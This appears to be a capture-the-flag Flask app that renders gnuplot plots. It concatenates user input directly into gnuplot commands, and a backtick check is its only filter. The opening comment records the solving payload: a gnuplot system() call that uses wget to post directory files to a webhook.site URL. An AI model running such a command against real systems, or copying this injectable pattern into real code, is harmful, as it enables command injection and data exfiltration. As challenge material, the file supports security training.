# trovato facendo system("wget --post-file $(echo *) https://webhook.site/d3c2dc68-0ba8-4415-be97-f2fa2f7c3835/")

from flask import Flask, render_template, request, abort
from flask import redirect, send_from_directory, url_for, send_file
from flask import make_response, send_file
import subprocess
import os
import io
import tempfile
import time

app = Flask(__name__)


def gnuplot_c(cmd):
    #
    # PyGnuplot is so great that I prefer to do this simple wrapper. \s
    # This ensure every connection has its instance of gnuplot. So
    # users can't interfere with each other
    #
    with open(os.devnull, 'wb') as devnull:
        proc = subprocess.Popen(['gnuplot', '-e', cmd], shell=False,
                                stdin=subprocess.PIPE,
                                stdout=devnull, stderr=devnull,
                                universal_newlines=True,)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()


@app.route('/')
def index():
    return render_template('index.html')


@app.route('/render', methods=['POST'])
def plotrender():
    c = request.form.get('data', None)
    if c is None:
        abort(405)
    if '`' in c:
        return 'No hackerz pls'  # gnuplot......c'mon
    with tempfile.NamedTemporaryFile() as temp:
        cmd = 'set terminal png size 200,200; set output "{}";unset ytics;unset xtics;'.format(
            temp.name)
        cmd += "plot " + c + "; quit"
        gnuplot_c(cmd)
        tmp = io.BytesIO(temp.read())

    to_send = send_file(tmp, mimetype='image/png')
    # send file doesn't support setting a filename with an inline content-disposition,
    # so we manually set the header
    response = make_response(to_send)
    response.headers['Content-Disposition'] = 'inline; filename="pyGnuPlot_out.png"'
    response.headers['Cache-Control'] = 'no-cache, no-store, must-revalidate'
    return response


if __name__ == "__main__":
    app.run(debug=True)